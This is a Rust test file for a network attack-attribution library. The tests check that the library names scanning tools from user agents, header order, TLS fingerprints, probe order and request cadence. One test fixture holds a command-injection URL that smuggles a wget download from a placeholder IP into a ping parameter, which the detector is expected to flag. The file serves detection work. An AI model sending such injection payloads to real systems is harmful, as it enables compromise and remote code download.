//! Tool identification from the tool library and from signatures.

mod common;

use common::*;
use rsh_attrib::*;

const TOOL: &str = "illustrative-scanner";

fn tool(a: &Attribution) -> Option<&ToolAttribution> {
    a.tools.iter().find(|t| t.id == TOOL)
}

fn ua(obs: Observation) -> Observation {
    with_header(
        obs,
        "User-Agent",
        b"IllustrativeScanner/0.0 (+https://example.invalid)",
    )
}

#[test]
fn single_indicators_and_combination() {
    let a = fixture_attributor();
    let r = a.attribute(&ua(http("GET", b"/")));
    let t = tool(&r).expect("user agent alone (0.6) reaches 0.5");
    assert!((t.confidence - 0.6).abs() < 1e-9);
    assert_eq!(t.name.as_deref(), Some("Illustrative Scanner"));
    assert_eq!(t.kind.as_deref(), Some("scanner"));
    assert_eq!(r.tool.as_deref(), Some(TOOL));
    // A tool is not a vulnerability finding.
    assert!(r.findings.is_empty());
    assert!(
        r.contributions
            .iter()
            .any(|c| c.source == SourceKind::ToolLibrary)
    );

    // Header order alone (0.4) stays below the threshold.
    let o = with_header(
        with_header(
            with_header(http("GET", b"/"), "Host", b"h"),
            "User-Agent",
            b"x",
        ),
        "Accept",
        b"*/*",
    );
    assert!(tool(&a.attribute(&o)).is_none());

    // User agent plus header order: 1 - 0.4 * 0.6 = 0.76.
    let o = with_header(
        with_header(
            with_header(http("GET", b"/"), "Host", b"h"),
            "User-Agent",
            b"IllustrativeScanner/0.0",
        ),
        "Accept",
        b"*/*",
    );
    let t = a.attribute(&o);
    let t = tool(&t).unwrap();
    assert!((t.confidence - 0.76).abs() < 1e-9, "{}", t.confidence);
    assert_eq!(t.evidence.len(), 2);

    // TLS fingerprint alone: 0.5, exactly the threshold.
    let mut o = http("GET", b"/");
    o.fingerprints.insert(
        "ja4".into(),
        "t00d0000illustrative_000000000000_000000000000".into(),
    );
    assert!(tool(&a.attribute(&o)).is_some());
}

#[test]
fn sequence_and_timing_indicators() {
    let a = fixture_attributor();
    let mut s = a.new_session();
    // Probe order (0.4) alone: not enough.
    a.attribute_in_session(&at(http("GET", b"/illustrative-probe-1"), 0), &mut s);
    let r = a.attribute_in_session(&at(http("GET", b"/illustrative-probe-2"), 100), &mut s);
    assert!(tool(&r).is_none());
    // Regular cadence of 100 ms over five observations adds 0.3: 1 - 0.6 * 0.7 = 0.58.
    a.attribute_in_session(&at(http("GET", b"/a"), 200), &mut s);
    a.attribute_in_session(&at(http("GET", b"/b"), 300), &mut s);
    let r = a.attribute_in_session(&at(http("GET", b"/c"), 400), &mut s);
    let t = tool(&r).expect("sequence plus cadence");
    assert!((t.confidence - 0.58).abs() < 1e-9, "{}", t.confidence);
    assert!(t.evidence.iter().any(|e| e == "cadence"));
    assert!(t.evidence.iter().any(|e| e == "probe-order"));
    let timing = s.timing().unwrap();
    assert_eq!(timing.median_interval_ms, 100.0);
}

#[test]
fn irregular_timing_does_not_count() {
    let a = fixture_attributor();
    let mut s = a.new_session();
    for (i, ts) in [0u64, 10, 900, 950, 5_000, 5_010].into_iter().enumerate() {
        a.attribute_in_session(&at(http("GET", format!("/{i}").as_bytes()), ts), &mut s);
    }
    let r = a.attribute_in_session(&ua(at(http("GET", b"/z"), 9_000)), &mut s);
    let t = tool(&r).unwrap();
    assert!(!t.evidence.iter().any(|e| e == "cadence"));
}

#[test]
fn indicators_are_sticky_within_a_session() {
    let a = fixture_attributor();
    let mut s = a.new_session();
    a.attribute_in_session(&ua(http("GET", b"/")), &mut s);
    let r = a.attribute_in_session(&http("GET", b"/next"), &mut s);
    assert!(tool(&r).is_some());
    // A fresh session does not inherit it.
    assert!(tool(&a.attribute(&http("GET", b"/next"))).is_none());
}

#[test]
fn required_indicator_and_min_confidence() {
    let a = attributor_from(
        r#"
version: 1
tools:
  - id: strict
    name: Strict
    min_confidence: 0.3
    indicators:
      - id: ua
        weight: 0.2
        required: true
        when: {field: http.header.user-agent, equals: strict/1}
      - id: path
        weight: 0.9
        when: {field: http.path, equals: /strict}
"#,
    );
    let find = |r: &Attribution| r.tools.iter().any(|t| t.id == "strict");
    assert!(
        !find(&a.attribute(&http("GET", b"/strict"))),
        "required indicator missing"
    );
    assert!(
        !find(&a.attribute(&with_header(http("GET", b"/"), "User-Agent", b"strict/1"))),
        "0.2 < 0.3"
    );
    assert!(find(&a.attribute(&with_header(
        http("GET", b"/strict"),
        "User-Agent",
        b"strict/1"
    ))));
}

#[test]
fn signatures_can_name_tools() {
    let a = fixture_attributor();
    let r = a.attribute(&ua(http(
        "GET",
        b"/eg-api/diag/ping?host=1;wget%20http://198.51.100.9/x",
    )));
    let ids: Vec<&str> = r.tools.iter().map(|t| t.id.as_str()).collect();
    assert!(ids.contains(&"illustrative-dropper"));
    assert!(ids.contains(&TOOL));
    let dropper = r
        .tools
        .iter()
        .find(|t| t.id == "illustrative-dropper")
        .unwrap();
    assert!(dropper.evidence.iter().any(|e| e.starts_with("signature:")));
    assert_eq!(r.findings[0].tools, vec!["illustrative-dropper".to_owned()]);
}
